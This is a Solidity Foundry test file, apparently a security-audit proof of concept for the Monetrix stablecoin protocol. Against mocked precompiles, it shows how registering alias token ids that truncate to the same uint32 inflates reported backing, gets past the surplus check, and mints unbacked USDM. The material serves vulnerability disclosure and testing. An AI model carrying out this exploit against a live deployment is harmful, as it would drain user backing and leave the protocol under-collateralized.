// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import "forge-std/Test.sol";
import "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import "../../src/tokens/USDM.sol";
import "../../src/tokens/sUSDM.sol";
import {sUSDMEscrow} from "../../src/tokens/sUSDMEscrow.sol";
import "../../src/core/MonetrixConfig.sol";
import "../../src/core/MonetrixVault.sol";
import "../../src/core/MonetrixAccountant.sol";
import "../../src/core/InsuranceFund.sol";
import "../../src/core/RedeemEscrow.sol";
import "../../src/core/YieldEscrow.sol";
import "../../src/core/PrecompileReader.sol";
import "../../src/governance/MonetrixAccessController.sol";
import "../../src/interfaces/HyperCoreConstants.sol";
import "../mocks/MockUSDC.sol";
import "../mocks/MockCoreDepositWallet.sol";

/// @dev Same keyed mock precompile the project's unit tests use (test/Monetrix.t.sol,
///      test/MonetrixAccountant.t.sol): response looked up by keccak(calldata),
///      128 zero bytes by default ("no position / zero balance").
contract MTHMockPrecompile {
    mapping(bytes32 => bytes) public responses;

    function setResponse(bytes calldata callData, bytes calldata response) external {
        responses[keccak256(callData)] = response;
    }

    fallback(bytes calldata data) external payable returns (bytes memory) {
        bytes memory r = responses[keccak256(data)];
        if (r.length == 0) return new bytes(128);
        return r;
    }
}

/// @title MTH-H1 PoC: uint32 truncation of the uint64 spotToken lets the same 0x811
///        supplied slot be registered as X, X+2^32, X+2*2^32 ... and multiplies backing.
contract MTH_H1_Test is Test {
    MockUSDC usdc;
    USDM usdm;
    sUSDM susdm;
    sUSDMEscrow unstakeEscrow;
    MonetrixConfig config;
    MonetrixVault vault;
    MonetrixAccountant accountant;
    RedeemEscrow redeemEscrow;
    YieldEscrow yieldEscrow;
    InsuranceFund insurance;
    MockCoreDepositWallet depositWallet;
    MonetrixAccessController acl;

    address admin = address(0xAD);
    address operator = address(0xBB);
    address user1 = address(0x1);
    address foundation = address(0xF0);
    address multisig = address(0xCC);

    // UETH-like hedge asset (same ids as test/Monetrix.t.sol::_whitelistEth)
    uint32 constant ETH_SPOT = 221;
    uint32 constant ETH_PERP = 4;
    uint64 constant ETH_SUPPLIED_WEI = 10e8; // 10 ETH, weiDecimals 8
    uint64 constant ETH_RAW_PX = 200_000; // $2000 * 10^(6 - szDec 4)
    uint256 constant ETH_NOTIONAL = 20_000e6; // 10 ETH * $2000 in 6-dp USDC

    uint256 constant DEPOSIT = 120_000e6;
    uint256 constant PROPOSED_YIELD = 1_000e6;

    function setUp() public {
        vm.startPrank(admin);
        usdc = new MockUSDC();
        depositWallet = new MockCoreDepositWallet(address(usdc));
        acl = MonetrixAccessController(
            address(new ERC1967Proxy(address(new MonetrixAccessController()), abi.encodeCall(MonetrixAccessController.initialize, (admin))))
        );
        usdm = USDM(address(new ERC1967Proxy(address(new USDM()), abi.encodeCall(USDM.initialize, (address(acl))))));
        insurance = InsuranceFund(
            address(new ERC1967Proxy(address(new InsuranceFund()), abi.encodeCall(InsuranceFund.initialize, (address(usdc), address(acl)))))
        );
        config = MonetrixConfig(
            address(
                new ERC1967Proxy(
                    address(new MonetrixConfig()),
                    abi.encodeCall(MonetrixConfig.initialize, (address(insurance), foundation, address(acl)))
                )
            )
        );
        susdm = sUSDM(
            address(
                new ERC1967Proxy(
                    address(new sUSDM()), abi.encodeCall(sUSDM.initialize, (address(usdm), address(config), address(acl)))
                )
            )
        );
        vault = MonetrixVault(
            address(
                new ERC1967Proxy(
                    address(new MonetrixVault()),
                    abi.encodeCall(
                        MonetrixVault.initialize,
                        (address(usdc), address(usdm), address(susdm), address(config), address(depositWallet), address(acl))
                    )
                )
            )
        );
        accountant = MonetrixAccountant(
            address(
                new ERC1967Proxy(
                    address(new MonetrixAccountant()),
                    abi.encodeCall(MonetrixAccountant.initialize, (address(vault), address(usdc), address(usdm), address(acl)))
                )
            )
        );
        redeemEscrow = RedeemEscrow(
            address(
                new ERC1967Proxy(
                    address(new RedeemEscrow()), abi.encodeCall(RedeemEscrow.initialize, (address(usdc), address(vault), address(acl)))
                )
            )
        );
        yieldEscrow = YieldEscrow(
            address(
                new ERC1967Proxy(
                    address(new YieldEscrow()), abi.encodeCall(YieldEscrow.initialize, (address(usdc), address(vault), address(acl)))
                )
            )
        );

        acl.grantRole(acl.GOVERNOR(), admin);
        acl.grantRole(acl.GUARDIAN(), admin);
        acl.grantRole(acl.OPERATOR(), operator);
        acl.grantRole(acl.UPGRADER(), admin);

        usdm.setVault(address(vault));
        susdm.setVault(address(vault));
        config.setCooldowns(3 days, 7 days);
        unstakeEscrow = new sUSDMEscrow(address(usdm), address(susdm));
        susdm.setEscrow(address(unstakeEscrow));

        vault.setAccountant(address(accountant));
        vault.setRedeemEscrow(address(redeemEscrow));
        vault.setYieldEscrow(address(yieldEscrow));
        vault.setMultisigVault(multisig);
        accountant.setConfig(address(config));
        // Governance-allowed max APR (15%), so Gate 4 is not what blocks the control.
        config.setMaxAnnualYieldBps(config.MAX_ANNUAL_YIELD_BPS_CAP());
        // Whitelist hedge asset X = 221 (perp 4)
        config.addTradeableAsset(MonetrixConfig.TradeableAsset({perpIndex: ETH_PERP, spotIndex: ETH_SPOT, spotPairAssetId: 10151}));
        vm.stopPrank();

        // Mock HyperCore read precompiles (project pattern: vm.etch a keyed mock).
        vm.etch(HyperCoreConstants.PRECOMPILE_ACCOUNT_MARGIN_SUMMARY, address(new MTHMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_SPOT_BALANCE, address(new MTHMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_ORACLE_PX, address(new MTHMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_VAULT_EQUITY, address(new MTHMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_SUPPLIED_BALANCE, address(new MTHMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_TOKEN_INFO, address(new MTHMockPrecompile()).code);
        vm.etch(HyperCoreConstants.PRECOMPILE_PERP_ASSET_INFO, address(new MTHMockPrecompile()).code);

        // 0x811: multisigVault has 10 ETH supplied (the ONLY real supplied position).
        MTHMockPrecompile(payable(HyperCoreConstants.PRECOMPILE_SUPPLIED_BALANCE)).setResponse(
            abi.encode(multisig, uint64(ETH_SPOT)), abi.encode(uint64(0), uint64(0), uint64(0), ETH_SUPPLIED_WEI)
        );
        // 0x807 oracle px for perp 4, 0x80C token info (weiDec 8), 0x80A perp info (szDec 4)
        MTHMockPrecompile(payable(HyperCoreConstants.PRECOMPILE_ORACLE_PX)).setResponse(
            abi.encode(ETH_PERP), abi.encode(ETH_RAW_PX)
        );
        PrecompileReader.TokenInfo memory ti = PrecompileReader.TokenInfo({
            name: "UETH",
            spots: new uint64[](0),
            deployerTradingFeeShare: 0,
            deployer: address(0),
            evmContract: address(0),
            szDecimals: 4,
            weiDecimals: 8,
            evmExtraWeiDecimals: 0
        });
        MTHMockPrecompile(payable(HyperCoreConstants.PRECOMPILE_TOKEN_INFO)).setResponse(abi.encode(ETH_SPOT), abi.encode(ti));
        PrecompileReader.PerpAssetInfo memory pi =
            PrecompileReader.PerpAssetInfo({coin: "ETH", marginTableId: 0, szDecimals: 4, maxLeverage: 25, onlyIsolated: false});
        MTHMockPrecompile(payable(HyperCoreConstants.PRECOMPILE_PERP_ASSET_INFO)).setResponse(abi.encode(ETH_PERP), abi.encode(pi));

        // Honest state: user deposits 120k USDC -> 120k USDM. 20k of it has left the
        // EVM vault (bridged to the multisig and now held as the 10 ETH supplied above);
        // modelled by setting the vault's EVM USDC to 100k. Backing == supply exactly.
        usdc.mint(user1, DEPOSIT);
        vm.startPrank(user1);
        usdc.approve(address(vault), DEPOSIT);
        vault.deposit(DEPOSIT);
        usdm.approve(address(susdm), 50_000e6);
        susdm.deposit(50_000e6, user1); // stakers exist, so distributeYield mints USDM
        vm.stopPrank();
        deal(address(usdc), address(vault), DEPOSIT - ETH_NOTIONAL);

        // Operator registers the real supplied slot X for the multisig (normal operation).
        vm.prank(operator);
        accountant.addMultisigSupplyToken(uint64(ETH_SPOT));

        vm.prank(admin);
        accountant.initializeSettlement();
        vm.warp(block.timestamp + 30 days); // Gate 2 passes, Gate 4 cap ~ 1479 USDC
    }

    function _gate4Cap() internal view returns (uint256) {
        uint256 elapsed = block.timestamp - accountant.lastSettlementTime();
        return usdm.totalSupply() * config.maxAnnualYieldBps() * elapsed / (10_000 * 365 days);
    }

    /// Control: honest registry (only X). Backing == supply, so Gate 3 rejects any yield.
    function test_control_noAlias_gate3Rejects() public {
        assertEq(accountant.multisigSuppliedLength(), 1);
        assertEq(accountant.totalBackingSigned(), int256(DEPOSIT), "backing = 100k EVM + 20k supplied ETH");
        assertEq(accountant.surplus(), 0);
        assertEq(accountant.distributableSurplus(), 0);
        assertGt(_gate4Cap(), PROPOSED_YIELD, "Gate 4 would allow it; Gate 3 is the binding check");

        vm.prank(operator);
        vm.expectRevert("Accountant: no distributable surplus");
        vault.settle(PROPOSED_YIELD);
        assertEq(usdc.balanceOf(address(yieldEscrow)), 0);
    }

    /// Attack: register X + 2^32 and X + 2*2^32. Each is a fresh uint64 key, passes the
    /// whitelist check via uint32 truncation, and reads X's 0x811 balance again.
    function test_attack_aliasEntries_inflateBacking_and_settlePhantomYield() public {
        int256 backingBefore = accountant.totalBackingSigned();
        int256 realSurplus = accountant.surplus();
        assertEq(realSurplus, 0);

        uint64 alias1 = uint64(ETH_SPOT) + (uint64(1) << 32);
        uint64 alias2 = uint64(ETH_SPOT) + (uint64(2) << 32);
        assertEq(uint32(alias1), ETH_SPOT);
        vm.startPrank(operator);
        accountant.addMultisigSupplyToken(alias1);
        accountant.addMultisigSupplyToken(alias2);
        vm.stopPrank();

        assertEq(accountant.multisigSuppliedLength(), 3, "same 0x811 slot registered 3 times");
        (uint64 t1, uint32 p1) = accountant.multisigSupplied(1);
        assertEq(t1, alias1);
        assertEq(p1, ETH_PERP);

        // Impact 1: backing / distributable surplus inflated by 2 x the supplied notional,
        // with no change at all in L1 or EVM state.
        int256 backingAfter = accountant.totalBackingSigned();
        assertEq(backingAfter - backingBefore, int256(2 * ETH_NOTIONAL), "backing +40k phantom");
        assertEq(accountant.distributableSurplus(), int256(2 * ETH_NOTIONAL), "distributable 40k, real 0");

        // Impact 2: settle accepts yield although real surplus is zero (Gate 3 bypassed).
        uint256 supplyBefore = usdm.totalSupply();
        vm.prank(operator);
        vault.settle(PROPOSED_YIELD);
        assertEq(usdc.balanceOf(address(yieldEscrow)), PROPOSED_YIELD, "user backing moved to YieldEscrow");
        assertEq(accountant.totalSettledYield(), PROPOSED_YIELD);

        // Impact 3: distributeYield mints unbacked USDM to sUSDM and sends USDC out.
        vm.prank(operator);
        vault.distributeYield();
        uint256 supplyAfter = usdm.totalSupply();
        assertGt(supplyAfter, supplyBefore, "unbacked USDM minted");

        // Real (de-aliased) solvency: drop the alias entries and measure true backing.
        vm.startPrank(operator);
        accountant.removeSuppliedEntry(true, 2);
        accountant.removeSuppliedEntry(true, 1);
        vm.stopPrank();
        int256 trueSurplus = accountant.surplus();
        emit log_named_int("true surplus after phantom yield (6dp)", trueSurplus);
        assertLt(trueSurplus, 0, "protocol now under-collateralized");
        assertLe(trueSurplus, -int256(supplyAfter - supplyBefore), "deficit >= minted USDM");
    }
}
